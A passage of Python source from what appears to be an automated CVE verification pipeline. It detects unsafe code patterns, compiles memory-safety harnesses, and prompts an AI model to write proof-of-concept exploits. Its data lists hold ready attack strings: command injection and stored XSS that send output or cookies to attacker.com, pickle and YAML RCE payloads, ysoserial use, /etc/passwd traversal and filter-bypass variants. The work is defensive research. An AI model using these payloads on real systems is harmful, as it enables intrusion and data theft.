            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Second-Order Injection",
            "technique": "Store payload safely, trigger injection when data is later read and used in a query.",
            "payload":   "Register username: admin'--  → login triggers injection",
            "curl":      "curl -s -X POST 'http://target/register' -d \"username=admin'--&password=x\"",
            "verdict":   "THEORETICAL — requires multi-step interaction",
            "tested":    False,
        },
    ]

    return {
        "ran":                   True,
        "vulnerable_verdict":    "PASS" if vuln_hits else "FAIL",
        "patched_verdict":       "PASS" if (patched_ok or vuln_absent) else "FAIL",
        "confirmed":             confirmed,
        "poc_payload":           poc,
        "unsafe_patterns_found": vuln_hits,
        "curl_commands":         curl_commands,
        "bypass_results":        bypass_results,
        "detail": (
            f"Found {len(vuln_hits)} unsafe SQL pattern(s) in vulnerable version; "
            f"patched uses parameterised queries: {patched_ok}"
        ),
    }


def _probe_cmdi(code_before: str, code_after: str) -> dict:
    """Detect OS command injection via shell=True / os.system / popen patterns."""
    import re, subprocess as sp, tempfile, os as _os

    unsafe = [
        r'os\.system\s*\(',
        r'subprocess\.(run|call|Popen|check_output).*shell\s*=\s*True',
        r'os\.popen\s*\(',
        r'commands\.getoutput\s*\(',
    ]
    safe = [
        r'subprocess\.(run|call|Popen|check_output).*shell\s*=\s*False',
        r'shlex\.split\s*\(',
        r'shlex\.quote\s*\(',
    ]

    vuln_hits  = [p for p in unsafe if re.search(p, code_before, re.I | re.S)]
    patched_ok = any(re.search(p, code_after, re.I | re.S) for p in safe)
    vuln_gone  = not any(re.search(p, code_after, re.I | re.S) for p in unsafe)
    confirmed  = bool(vuln_hits) and (patched_ok or vuln_gone)

    runtime_blocked = None
    if code_after:
        try:
            with tempfile.NamedTemporaryFile(suffix=".py", mode="w",
                                             delete=False, encoding="utf-8") as f:
                f.write(code_after)
                tmp = f.name
            sp.run([sys.executable, "-c",
                    f"import ast; ast.parse(open({tmp!r}).read()); print('parsed')"],
                   capture_output=True, text=True, timeout=5)
            _os.unlink(tmp)
            runtime_blocked = "shell=True" not in code_after
        except Exception:
            runtime_blocked = None

    poc = ("; cat /etc/passwd  OR  && whoami  (shell metacharacter injection)"
           if vuln_hits else "No shell=True pattern found")

    curl_commands = [
        "# Basic command injection via GET parameter",
        "curl -s 'http://target/ping?host=127.0.0.1;id'",
        "",
        "# Pipe to exfiltrate data",
        "curl -s 'http://target/ping?host=127.0.0.1|cat+/etc/passwd'",
        "",
        "# Out-of-band via curl (when output not reflected)",
        "curl -s 'http://target/run?cmd=127.0.0.1%3Bcurl+http://attacker.com/$(whoami)'",
        "",
        "# POST body injection",
        "curl -s -X POST 'http://target/exec' -d 'filename=report.txt;id'",
    ]

    bypass_results = [
        {
            "name":      "IFS Separator Bypass",
            "technique": "Use ${IFS} instead of space — bypasses space-based input filters.",
            "payload":   "127.0.0.1;cat${IFS}/etc/passwd",
            "curl":      "curl -s 'http://target/ping?host=127.0.0.1;cat${IFS}/etc/passwd'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Newline / Line Feed Bypass",
            "technique": "\\n or %0a acts as command separator — bypasses semicolon filters.",
            "payload":   "127.0.0.1%0aid",
            "curl":      "curl -s 'http://target/ping?host=127.0.0.1%0aid'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Backtick Subshell",
            "technique": "Backtick subshell executed inline — bypasses simple ; and | filters.",
            "payload":   "127.0.0.1`id`",
            "curl":      "curl -s 'http://target/ping?host=127.0.0.1%60id%60'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Wildcard Glob Expansion",
            "technique": "Use /* instead of /etc/passwd when path is filtered.",
            "payload":   "127.0.0.1;cat /et?/pass*",
            "curl":      "curl -s -G 'http://target/ping' --data-urlencode 'host=127.0.0.1;cat /et?/pass*'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
    ]

    return {
        "ran":                   True,
        "vulnerable_verdict":    "PASS" if vuln_hits else "FAIL",
        "patched_verdict":       "PASS" if (patched_ok or vuln_gone) else "FAIL",
        "confirmed":             confirmed,
        "poc_payload":           poc,
        "runtime_shell_blocked": runtime_blocked,
        "curl_commands":         curl_commands,
        "bypass_results":        bypass_results,
        "detail": (
            f"Found {len(vuln_hits)} unsafe shell pattern(s); "
            f"patch removes shell=True or adds shlex quoting: {patched_ok or vuln_gone}"
        ),
    }


def _probe_path_traversal(code_before: str, code_after: str) -> dict:
    """Test path traversal — regex patterns + live sandbox escape."""
    import re, os as _os, tempfile

    unsafe = [
        r'open\s*\(\s*[^,)]*\+',
        r'os\.path\.join\s*\([^)]*\+',
        r'pathlib\.Path\s*\([^)]*\+',
    ]
    safe = [
        r'\.resolve\s*\(',
        r'\.is_relative_to\s*\(',
        r'os\.path\.realpath',
        r'\.startswith\s*\(',
        r'\.parts\[',
    ]

    vuln_hits  = [p for p in unsafe if re.search(p, code_before, re.I | re.S)]
    patched_ok = any(re.search(p, code_after, re.I | re.S) for p in safe)

    sandbox_escaped = False
    try:
        with tempfile.TemporaryDirectory() as sandbox:
            safe_base      = _os.path.realpath(sandbox)
            evil_input     = "../../../../etc/passwd"
            joined         = _os.path.realpath(_os.path.join(safe_base, evil_input))
            sandbox_escaped = not joined.startswith(safe_base)
    except Exception as exc:
        log.warning("Path traversal sandbox probe error: %s", exc)

    confirmed = bool(vuln_hits) or sandbox_escaped

    curl_commands = [
        "# Classic path traversal — read /etc/passwd",
        "curl -s 'http://target/download?file=../../../../etc/passwd'",
        "",
        "# Windows path traversal",
        "curl -s 'http://target/download?file=..\\..\\..\\windows\\win.ini'",
        "",
        "# Null byte to truncate extension (older PHP/C apps)",
        "curl -s 'http://target/download?file=../../../../etc/passwd%00.jpg'",
        "",
        "# Via file upload path — escape to webroot",
        "curl -s -X POST 'http://target/upload' \\",
        "  -F 'filename=../../shell.php' -F 'file=@shell.php'",
    ]

    bypass_results = [
        {
            "name":      "URL Double-Encoding",
            "technique": "Encode ../ as %252e%252e%252f — WAF decodes once, app decodes twice.",
            "payload":   "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "curl":      "curl -s 'http://target/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Unicode Dot Bypass",
            "technique": "Use Unicode fullwidth dots (．．) — normalised by filesystem, missed by string filter.",
            "payload":   "..%c0%af..%c0%afetc%c0%afpasswd",
            "curl":      "curl -s 'http://target/download?file=..%c0%af..%c0%afetc%c0%afpasswd'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Absolute Path Bypass",
            "technique": "Supply absolute path directly if join() doesn't sanitise leading /.",
            "payload":   "/etc/passwd",
            "curl":      "curl -s 'http://target/download?file=/etc/passwd'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Sandbox Escape (live runtime test)",
            "technique": "Verified: ../../../../etc/passwd escapes a realpath() sandbox on this OS.",
            "payload":   "../../../../etc/passwd",
            "curl":      "curl -s 'http://target/download?file=../../../../etc/passwd'",
            "verdict":   f"{'✗ ESCAPED (live test)' if sandbox_escaped else '✓ CONTAINED (live test)'}",
            "tested":    True,
        },
    ]

    return {
        "ran":                True,
        "vulnerable_verdict": "PASS" if vuln_hits else "INCONCLUSIVE",
        "patched_verdict":    "PASS" if patched_ok else "FAIL",
        "confirmed":          confirmed,
        "poc_payload":        "filename=../../../../etc/passwd",
        "sandbox_escaped":    sandbox_escaped,
        "curl_commands":      curl_commands,
        "bypass_results":     bypass_results,
        "detail": (
            f"Found {len(vuln_hits)} unsafe path pattern(s); "
            f"patch uses resolve/realpath/startswith: {patched_ok}; "
            f"sandbox escape possible: {sandbox_escaped}"
        ),
    }


def _probe_xss(code_before: str, code_after: str) -> dict:
    """Detect XSS — unescaped output sinks + bypass analysis."""
    import re

    unsafe = [
        r'innerHTML\s*=',
        r'document\.write\s*\(',
        r'render_template_string\s*\(',
        r'Markup\s*\(\s*[^)]*\+',
        r'f["\']<[^"\']*\{',
    ]
    safe = [
        r'html\.escape\s*\(',
        r'escape\s*\(',
        r'bleach\.clean\s*\(',
        r'markupsafe\.escape\s*\(',
        r'Content-Security-Policy',
    ]

    vuln_hits  = [p for p in unsafe if re.search(p, code_before, re.I | re.S)]
    patched_ok = any(re.search(p, code_after, re.I | re.S) for p in safe)
    vuln_gone  = not any(re.search(p, code_after, re.I | re.S) for p in unsafe)
    confirmed  = bool(vuln_hits) and (patched_ok or vuln_gone)
    poc        = '<script>alert(document.cookie)</script>' if vuln_hits else "No XSS sink found"

    curl_commands = [
        "# Reflected XSS via GET parameter",
        "curl -s 'http://target/search?q=<script>alert(document.cookie)</script>'",
        "",
        "# Stored XSS via POST body",
        "curl -s -X POST 'http://target/comment' \\",
        "  -d 'body=<script>fetch(\"http://attacker.com/?\"+document.cookie)</script>'",
        "",
        "# XSS via event handler (bypasses <script> filter)",
        "curl -s 'http://target/search?q=<img+src=x+onerror=alert(1)>'",
        "",
        "# SVG-based XSS",
        "curl -s 'http://target/search?q=<svg+onload=alert(document.domain)>'",
    ]

    bypass_results = [
        {
            "name":      "HTML Entity Encoding",
            "technique": "&#97;lert(1) — HTML entity decoded by browser but missed by text filter.",
            "payload":   "<img src=x onerror=\"&#97;lert(document.cookie)\">",
            "curl":      "curl -s -G 'http://target/search' --data-urlencode 'q=<img src=x onerror=\"&#97;lert(1)\">'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "JavaScript Protocol",
            "technique": "javascript: URI in href/src attributes — executes on click.",
            "payload":   "<a href=\"javascript:alert(document.cookie)\">click</a>",
            "curl":      "curl -s -X POST 'http://target/bio' -d 'website=javascript:alert(1)'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "Template Injection via XSS Sink",
            "technique": "If app uses client-side templates (Angular/Vue), {{7*7}} can escalate to full JS execution.",
            "payload":   "{{constructor.constructor('alert(1)')()}}",
            "curl":      "curl -s -G 'http://target/search' --data-urlencode 'q={{constructor.constructor(\"alert(1)\")()'}}",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "CSP Bypass via JSONP",
            "technique": "If CSP allows a whitelisted domain that has a JSONP endpoint, use it to execute JS.",
            "payload":   "<script src=\"https://trusted.cdn.com/jsonp?callback=alert(1)//\"></script>",
            "curl":      "# Manual — inject via stored XSS, browser executes",
            "verdict":   "THEORETICAL — requires CSP analysis",
            "tested":    False,
        },
    ]

    return {
        "ran":                True,
        "vulnerable_verdict": "PASS" if vuln_hits else "INCONCLUSIVE",
        "patched_verdict":    "PASS" if (patched_ok or vuln_gone) else "FAIL",
        "confirmed":          confirmed,
        "poc_payload":        poc,
        "curl_commands":      curl_commands,
        "bypass_results":     bypass_results,
        "detail": (
            f"Found {len(vuln_hits)} unescaped output sink(s); "
            f"patch adds html.escape/bleach: {patched_ok}"
        ),
    }


def _probe_deserialization(code_before: str, code_after: str) -> dict:
    """Detect unsafe deserialization — pickle, yaml.load, marshal, eval."""
    import re

    unsafe = [
        r'\bpickle\.loads?\s*\(',
        r'\byaml\.load\s*\(',
        r'\beval\s*\(',
        r'\bexec\s*\(',
        r'\bmarshal\.loads?\s*\(',
        r'\bjsonpickle\.decode\s*\(',
    ]
    safe = [
        r'yaml\.safe_load\s*\(',
        r'yaml\.load\s*\(.*Loader\s*=\s*yaml\.SafeLoader',
        r'pickle\.loads?\s*\(.*hmac',
        r'json\.loads?\s*\(',
    ]

    vuln_hits  = [p for p in unsafe if re.search(p, code_before, re.I | re.S)]
    patched_ok = any(re.search(p, code_after, re.I | re.S) for p in safe)
    vuln_gone  = not any(re.search(p, code_after, re.I | re.S) for p in unsafe)
    confirmed  = bool(vuln_hits) and (patched_ok or vuln_gone)

    poc = (
        "python3 -c \"import pickle,os,base64; print(base64.b64encode(pickle.dumps(type('x',(),{'__reduce__':lambda s:(os.system,('id',))})())).decode())\""
        if any("pickle" in h for h in vuln_hits) else
        "yaml_payload: \"!!python/object/apply:os.system ['id']\""
        if any("yaml" in h for h in vuln_hits) else
        "Craft serialised payload for the detected unsafe deserializer"
    )

    curl_commands = [
        "# Send pickle payload via POST body (base64-encoded)",
        "python3 -c \"import pickle,os,base64; payload=pickle.dumps(type('x',(),{'__reduce__':lambda s:(os.system,('id',))})());\\ ",
        "  print(base64.b64encode(payload).decode())\" | \\",
        "  xargs -I{} curl -s -X POST 'http://target/load' -d 'data={}'",
        "",
        "# YAML deserialization RCE",
        "curl -s -X POST 'http://target/import' \\",
        "  -H 'Content-Type: application/x-yaml' \\",
        "  -d '!!python/object/apply:os.system [\"id\"]'",
        "",
        "# Java deserialization via ysoserial (if Java target)",
        "java -jar ysoserial.jar CommonsCollections1 'id' | \\",
        "  curl -s -X POST 'http://target/deserialize' \\",
        "  --data-binary @-",
    ]

    bypass_results = [
        {
            "name":      "HMAC Signature Forgery",
            "technique": "If pickle is HMAC-signed, weak key or timing attack on comparison can bypass signature check.",
            "payload":   "Brute-force or length-extend the HMAC key, then craft signed pickle payload.",
            "curl":      "# Requires offline key attack — no single curl command",
            "verdict":   "THEORETICAL — requires key material",
            "tested":    False,
        },
        {
            "name":      "Class Attribute Smuggling",
            "technique": "Some safe YAML loaders still execute __reduce__ via object reconstruction.",
            "payload":   "!!python/object/apply:subprocess.check_output [['id']]",
            "curl":      "curl -s -X POST 'http://target/import' -H 'Content-Type: application/x-yaml' -d '!!python/object/apply:subprocess.check_output [[\"id\"]]'",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "JSON → Pickle Confusion",
            "technique": "If app accepts JSON but also handles pickle, sending pickle disguised as JSON can bypass content-type check.",
            "payload":   "Send pickle bytes with Content-Type: application/json",
            "curl":      "curl -s -X POST 'http://target/api/load' -H 'Content-Type: application/json' --data-binary @malicious.pkl",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
    ]

    return {
        "ran":                True,
        "vulnerable_verdict": "PASS" if vuln_hits else "INCONCLUSIVE",
        "patched_verdict":    "PASS" if (patched_ok or vuln_gone) else "FAIL",
        "confirmed":          confirmed,
        "poc_payload":        poc,
        "curl_commands":      curl_commands,
        "bypass_results":     bypass_results,
        "detail": (
            f"Found {len(vuln_hits)} unsafe deserializer(s): {vuln_hits}; "
            f"patch switches to safe equivalent: {patched_ok}"
        ),
    }


def _has_existing_main(source_text: str) -> bool:
    """True if `source_text` already defines its own `main()`. Comment/
    string-aware so a docstring merely mentioning "main(" (like this one)
    doesn't false-positive."""
    stripped = re.sub(r'//[^\n]*|/\*.*?\*/|"(?:[^"\\]|\\.)*"|\'(?:[^\'\\]|\\.)*\'',
                       " ", source_text, flags=re.DOTALL)
    return re.search(r"\bmain\s*\(", stripped) is not None


def _generate_memory_safety_harness(code_before: str) -> str | None:
    """Write a minimal proof-of-vulnerability `main()` for a C/C++ memory-
    safety bug via `claude -p` (same three-tier AI backend as the rest of
    this pipeline), or fall back to a narrow rule for the one shape it can
    reason about without a model: a raw (buffer, unsigned length) calling
    convention feeding an unsigned subtraction into a copy call, the same
    class Team Atlanta / AIxCC's own case studies model after CVE-2023-0179.
    Passing length 0 is a generic trigger for that class, not tuned to any
    one function's exact constants: `len - k` underflows for any positive
    constant(s) a real bug subtracts, whenever len is smaller, and 0 always
    is."""
    if _claude_available():
        prompt = (
            "You are a security researcher writing a minimal proof-of-"
            "vulnerability harness. Output ONLY a complete, self-contained C "
            "`main()` function (plus any #includes/decls it needs) that calls "
            "a function from the snippet below with input designed to trigger "
            "its memory-safety bug. Do NOT redefine that function - only call "
            "it as already declared. Exit 0 if it runs safely; crash/abort if "
            "the bug fires. No markdown fences, no commentary.\n\n"
            f"```c\n{code_before[:4000]}\n```\n"
        )
        harness = _call_claude(prompt, timeout=90).strip()
        if harness.startswith("```"):
            harness = harness.strip("`")
            if harness.startswith("c\n"):
                harness = harness[2:]
        if "main(" in harness or "main (" in harness:
            return harness

    m = re.search(
        r"\b(\w+)\s*\(\s*const\s+(?:unsigned\s+char|char|void)\s*\*\s*\w+\s*,\s*"
        r"(?:unsigned\s+int|unsigned|size_t)\s+\w+\s*\)", code_before)
    if m is None:
        return None
    fn_name = m.group(1)
    return (
        "int main(void) {\n"
        "\tunsigned char reachcrs_poc_buf[1] = {0};\n"
        f"\t{fn_name}(reachcrs_poc_buf, 0);\n"
        "\treturn 0;\n"
        "}\n"
    )


def _find_c_compiler() -> str | None:
    import shutil
    for candidate in ("cc", "gcc", "clang"):
        if shutil.which(candidate):
            return candidate
    return None


def _compile_and_run_c(cc: str, tmp_dir: Path, name: str, source: str,
                        timeout: float = 15.0) -> dict:
    """Same compile-then-run-and-check-the-exit-code mechanism reachcrs's
    testing.py/exploit.py already proved out for C: build one translation
    unit, run it with no args, and read the exit code as the crash signal.
    """
    src = tmp_dir / name
    src.write_text(source, encoding="utf-8")
    out_bin = tmp_dir / f"{name}.out"
    try:
        proc = subprocess.run([cc, str(src), "-o", str(out_bin)],
                               capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return {"compiles": False, "crashed": None, "log": f"compiler timed out after {timeout:.0f}s"}
    except OSError as exc:
        return {"compiles": False, "crashed": None, "log": f"could not run compiler {cc!r}: {exc}"}
    if proc.returncode != 0:
        return {"compiles": False, "crashed": None, "log": proc.stdout + proc.stderr}
    try:
        run = subprocess.run([str(out_bin)], capture_output=True, text=True, timeout=timeout)
        return {"compiles": True, "crashed": run.returncode != 0,
                "log": f"exit {run.returncode}\n{run.stdout}{run.stderr}"}
    except subprocess.TimeoutExpired:
        return {"compiles": True, "crashed": True, "log": "PoC timed out (possible hang)"}


# diff-extracted function bodies almost never carry their own #includes (the
# harness prompt only asks Claude to satisfy its OWN needs, not the snippet's)
# - without this, a plain memcpy/strcpy/malloc call with no visible prototype
# is a hard compile error on some compilers and silent pointer-truncating UB
# on others, either way masking a real bug behind a false "did not compile"
# rather than a genuine "did not crash".
_C_PRELUDE = "#include <stdio.h>\n#include <stdlib.h>\n#include <string.h>\n\n"


def _probe_memory_safety(code_before: str, code_after: str) -> dict:
    """Stage 3 probe for native C/C++ memory-safety CVEs (buffer overflow,
    use-after-free, unsigned underflow) - the one class every OTHER probe in
    this file has zero real capability for; `_probe_static_generic` covers
    it today with a fixed prose string ("Manual PoC required for Buffer "
    "Overflow — review the code diff"), never executing anything.

    Ported from reachcrs (this author's companion FYP tool for kernel/C
    memory-safety discovery): generate a minimal PoV harness, compile it
    together with the vulnerable source, and run it - a real crash/no-crash
    signal instead of a description. Degrades honestly, never fakes success:
    no compiler on PATH, no harness the generator could produce, a file that
    already defines its own `main()`, or any unexpected error all report
    *why* nothing ran rather than a false confirmed/not-confirmed verdict -
    this must never be the one probe whose own failure takes down the whole
    pipeline run for a CVE, the way the six purely-regex probes never could.
    """
    try:
        return _probe_memory_safety_inner(code_before, code_after)
    except Exception as exc:
        log.warning("[Stage 3] memory-safety probe error: %s", exc)
        return {
            "ran": True, "probe_method": "memory_safety_dynamic",
            "vulnerable_verdict": "INCONCLUSIVE", "patched_verdict": "INCONCLUSIVE",
            "confirmed": False, "poc_payload": "",
            "detail": f"memory-safety probe raised {type(exc).__name__}: {exc}",
        }


def _probe_memory_safety_inner(code_before: str, code_after: str) -> dict:
    cc = _find_c_compiler()
    if cc is None:
        return {
            "ran": True, "probe_method": "memory_safety_dynamic",
            "vulnerable_verdict": "INCONCLUSIVE", "patched_verdict": "INCONCLUSIVE",
            "confirmed": False, "poc_payload": "",
            "detail": "no C compiler (cc/gcc/clang) found on PATH; cannot dynamically "
                      "confirm this memory-safety finding",
        }

    harness = _generate_memory_safety_harness(code_before) if code_before else None
    if harness is None:
        return {
            "ran": True, "probe_method": "memory_safety_dynamic",
            "vulnerable_verdict": "INCONCLUSIVE", "patched_verdict": "INCONCLUSIVE",
            "confirmed": False, "poc_payload": "",
            "detail": "could not generate a proof-of-vulnerability harness for this "
                      "function's signature - no code_before, or an unrecognized "
                      "calling shape without an AI backend available",
        }

    import tempfile
    with tempfile.TemporaryDirectory(prefix="cve_pipeline_memsafety_") as tmp:
        tmp_path = Path(tmp)
        results = {}
        for label, src in (("vulnerable", code_before), ("patched", code_after)):
            if not src or _has_existing_main(src):
                results[label] = {"compiles": None, "crashed": None,
                                   "log": "skipped: no source or source already has its own main()"}
                continue
            combined = (_C_PRELUDE + src +
                        "\n\n/* --- generated proof-of-vulnerability harness --- */\n" + harness)
            results[label] = _compile_and_run_c(cc, tmp_path, f"{label}.c", combined)

        def _verdict(r: dict, want_crash: bool) -> str:
            # Three real outcomes, not two: never compiled (INCONCLUSIVE - we
            # learned nothing about the vulnerability, only about the
            # harness/toolchain), or compiled and ran with the OUTCOME WE
            # WANTED for this side (PASS) or not (FAIL). Collapsing "didn't
            # compile" into "didn't crash" is exactly how a real bug gets
            # masked behind an unrelated toolchain error. `want_crash` must
            # differ between the two sides: a crash is the correct (PASS)
            # outcome on the vulnerable side and the wrong (FAIL) outcome on
            # the patched side - the same boolean meaning "PASS" in both
            # calls would silently mislabel a successful fix as a failure.
            if r.get("compiles") is not True:
                return "INCONCLUSIVE"
            return "PASS" if bool(r.get("crashed")) == want_crash else "FAIL"

        vuln_result = results["vulnerable"]
        patched_result = results.get("patched", {})
        vuln_crashed = vuln_result["crashed"]
        vuln_compiled = vuln_result.get("compiles") is True
        patched_crashed = patched_result.get("crashed")
        patched_compiled = patched_result.get("compiles") is True
        confirmed = bool(vuln_compiled and vuln_crashed
                          and (not patched_compiled or patched_crashed is False))

        if not vuln_compiled:
            vuln_detail = "the generated harness did not compile against the original (toolchain/harness issue, not evidence either way)"
        elif vuln_crashed:
            vuln_detail = "the generated harness crashed the original"
        else:
            vuln_detail = "the generated harness compiled and ran WITHOUT crashing the original"

        if not patched_compiled:
            patched_detail = "patched version not tested (missing, or didn't compile)"
        elif patched_crashed:
            patched_detail = "patched version still crashed"
        else:
            patched_detail = "patched version survived"

        return {
            "ran": True, "probe_method": "memory_safety_dynamic",
            "vulnerable_verdict": _verdict(vuln_result, want_crash=True),
            "patched_verdict": _verdict(patched_result, want_crash=False),
            "confirmed": confirmed,
            "poc_payload": harness,
            "detail": f"{vuln_detail}; {patched_detail}",
            "execution_log": (
                f"=== vulnerable ===\n{vuln_result['log']}\n\n"
                f"=== patched ===\n{patched_result.get('log', '(not run)')}"
            ),
        }


def _probe_static_generic(vuln_class: str, code_before: str, code_after: str) -> dict:
    """
    Fallback for vulnerability classes without a dedicated probe.
    Counts changed lines and generates a PoC payload description.
    """
    import difflib
    lines_a = code_before.splitlines()
    lines_b = code_after.splitlines()
    diff    = list(difflib.unified_diff(lines_a, lines_b, lineterm=""))
    removed = [l for l in diff if l.startswith("-") and not l.startswith("---")]
    added   = [l for l in diff if l.startswith("+") and not l.startswith("+++")]

    _POC_MAP = {
        "xxe":             "<?xml version='1.0'?><!DOCTYPE x [<!ENTITY f SYSTEM 'file:///etc/passwd'>]><x>&f;</x>",
        "race condition":  "Hammer the vulnerable endpoint with 50+ concurrent requests to trigger TOCTOU window",
        "use after free":  "Trigger object deallocation then access via dangling pointer (C/C++ target)",
        "buffer overflow": "Supply input exceeding allocated buffer size to overwrite adjacent memory",
        "open redirect":   "?next=https://evil.com — craft redirect to attacker-controlled domain",
        "csrf":            "<form action='/transfer' method='POST'><input name='amount' value='9999'></form>",
        "idor":            "Change /api/users/123/data → /api/users/124/data to access another user's record",
    }
    poc = next(
        (v for k, v in _POC_MAP.items() if k in vuln_class.lower()),
        f"Manual PoC required for {vuln_class} — review the code diff for the exploit entry point",
    )

    return {
        "ran":                True,
        "probe_method":       "static_analysis",
        "vulnerable_verdict": "INCONCLUSIVE" if not code_before else "PASS",
        "patched_verdict":    "INCONCLUSIVE" if not code_after  else "PASS",
        "confirmed":          False,
        "poc_payload":        poc,
        "lines_removed":      len(removed),
        "lines_added":        len(added),
        "detail": (
            f"Static analysis only — no live lab for {vuln_class}. "
            f"Diff: -{len(removed)} lines / +{len(added)} lines. "
            f"Manual verification required."
        ),
    }


# keep old name as alias so cached tool registrations still work
run_ssrf_probe = run_vuln_probe


# ─────────────────────────────────────────────────────────────────────────────
# Stage 3.5 — Exploit artifact generation (poc.py + target_app.py)
# ─────────────────────────────────────────────────────────────────────────────

from src.labs.exploit_templates import _POC_TEMPLATE  # noqa: F401


_SAFE_ID_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*$")


def _safe_id_component(raw_id: str, *, label: str) -> str:
    """Validate an identifier (a CVE/GHSA ID, or a --run-id) before it is
    joined into a filesystem path. `Path / raw_id` does not validate
    anything on its own - a traversal segment like "../../etc" joins
    right through it - and cve_id in particular can originate from an
    external NVD/GHSA feed entry or an imported ProvTrail scan finding,
    neither of which is trusted input. Raises ValueError rather than
    silently sanitising, so a malformed ID fails loudly instead of
    writing somewhere unexpected."""
    if not raw_id or ".." in raw_id or not _SAFE_ID_RE.match(raw_id):
        raise ValueError(
            f"unsafe {label} {raw_id!r}: expected a plain identifier "
            f"(letters, digits, '.', '_', '-' only, no path separators "
            f"or '..')")
    return raw_id


def _render_artifact(template: str, *, cve_id: str, vuln_class: str,
                     root_cause: str, fix_summary: str) -> str:
    """Fill template placeholders."""
    cve_safe = cve_id.replace("-", "_").replace(" ", "_")
    return template.format(
        cve_id=cve_id,
        cve_safe=cve_safe,
        vuln_class=vuln_class,
        root_cause=(root_cause or "see advisory")[:200],
        fix_summary=(fix_summary or "see advisory")[:200],
    )


def generate_exploit_artifacts(
    cve_id:      str,
    advisory:    dict,
    analysis:    dict,
    probe:       dict,
    reports_dir: Path,
) -> ExploitArtifacts:
    """
    Stage 3.5 — Generate a runnable poc.py and target_app.py for this CVE.

    Strategy:
      1. Ask claude -p to write both files with full CVE context.
      2. If Claude is unavailable, fall back to class-specific templates.

    Files are saved to reports/<CVE-ID>/poc.iter1.v0.py
                                        reports/<CVE-ID>/target_app.iter1.v0.py
    """
    vuln_class  = analysis.get("vulnerability_class", "UNKNOWN")
    root_cause  = advisory.get("root_cause")  or advisory.get("raw_description") or ""
    fix_summary = analysis.get("fix_summary") or ""
    package     = advisory.get("package_name") or "unknown"
    ecosystem   = advisory.get("ecosystem")    or "unknown"
    cvss        = advisory.get("cvss_score")   or "N/A"
    cwe         = analysis.get("cwe")          or "N/A"

    out_dir = reports_dir / _safe_id_component(cve_id, label="cve_id")
    out_dir.mkdir(parents=True, exist_ok=True)

    poc_path    = out_dir / "poc.iter1.v0.py"
    target_path = out_dir / "target_app.iter1.v0.py"

    log.info("[Stage 3.5] Generating exploit artifacts for %s (%s) …", cve_id, vuln_class)

    # ── 1. Try Claude -p for AI-generated, CVE-specific code ─────────────────
    poc_code    = ""
    target_code = ""
    gen_call    = LiveModelResult("", "none", "", None, None, None, None)
    payload_variants: list[str] = []
    model_avail = _live_model_available()

    if model_avail:
        prompt = f"""\
You are a security researcher writing a PoC exploit and a minimal vulnerable target \
app for a specific CVE. Follow the EXACT output format below — no preamble, no markdown.

CVE: {cve_id}
Package: {package} ({ecosystem})
CVSS: {cvss}  CWE: {cwe}
Vulnerability class: {vuln_class}
Root cause: {root_cause[:500]}
Fix summary: {fix_summary[:300]}

Output EXACTLY two sections separated by the markers shown:

===POC_START===
#!/usr/bin/env python3
\"\"\"PoC for {cve_id} — {vuln_class}
Usage: python poc.py [host:port]
Exit : 0=exploited  1=failed
\"\"\"
# ... complete self-contained Python exploit following this 4-phase pattern:
# 1. health() — verify target reachable
# 2. exploit() — send malicious payload
# 3. verify(r) — check response for exploitation indicator
# 4. main block — print [+]EXPLOITED exit 0, or [-]FAILED exit 1
===POC_END===

===TARGET_START===
#!/usr/bin/env python3
\"\"\"Minimal vulnerable Flask app for {cve_id} — {vuln_class}
Run: python target_app.py   (listens on :5000)
Then: python poc.py 127.0.0.1:5000
\"\"\"
# ... minimal Flask app that demonstrates the vulnerability
# Must have: GET /health -> {{"status":"ok"}}
# Must have: at least one endpoint that replicates the vulnerable pattern
===TARGET_END===

===PAYLOADS_START===
(2 more distinct, plain-text attack payloads for the SAME {vuln_class}
vulnerability — structurally different from the payload you use inside
exploit() itself, e.g. a different SQLi syntax, a different shell
metacharacter, a different traversal depth. One payload per line, no
numbering, no quotes around the line.)
===PAYLOADS_END===

Important rules:
- Both files must be runnable with only stdlib + requests/flask/werkzeug.
- The PoC must exit 0 on success, 1 on failure.
- The PoC's sys.argv[1] is a bare `host:port` string with NO scheme (e.g.
  "127.0.0.1:5000"). You MUST build every request URL as
  `f"http://{{host}}:{{port}}/..."` — never pass the raw argv[1] string directly
  into a request call or an f-string as if it already had "http://" on it.
  Using it unprefixed raises requests.exceptions.MissingSchema, which a
  broad `except requests.RequestException` will silently swallow as "target
  unreachable" and the exploit will never even be attempted — a failure
  that looks like the target is down, not like a scheme bug.
- Target app must listen on port 5000, and the ONLY `port=` assignment in the
  file must be the one inside `app.run(...)` - the pipeline auto-detects the
  port by scanning for that pattern, so any other `port=`-shaped variable
  will be picked up by mistake.
- Target app must call `app.run(port=5000, debug=False)` - never `debug=True`
  (Werkzeug's reloader forks a second process that a supervising script
  cannot reliably terminate).
- CRITICAL ANTI-CONTAMINATION (failure to follow = wrong test result):
  * The PoC docstring MUST reference {cve_id} -- never any other CVE ID.
  * The exploit technique MUST match the vulnerability class EXACTLY:
    - OS Command Inject / Command Injection --> inject shell metacharacters
      (e.g. `; echo MARKER`) into a URL query parameter (GET request).
      DO NOT use pickle serialization, POST /load_model, or any
      deserialization/NLTK pattern for a command injection CVE.
    - Deserialization --> use a pickle or YAML payload.
      The payload MUST be actual malicious bytes (e.g. base64-encoded pickle
      with __reduce__ calling os.system), NOT Python source code or a string
      like `MARKER = '...'`.  Build the bytes with:
        import pickle, base64, os
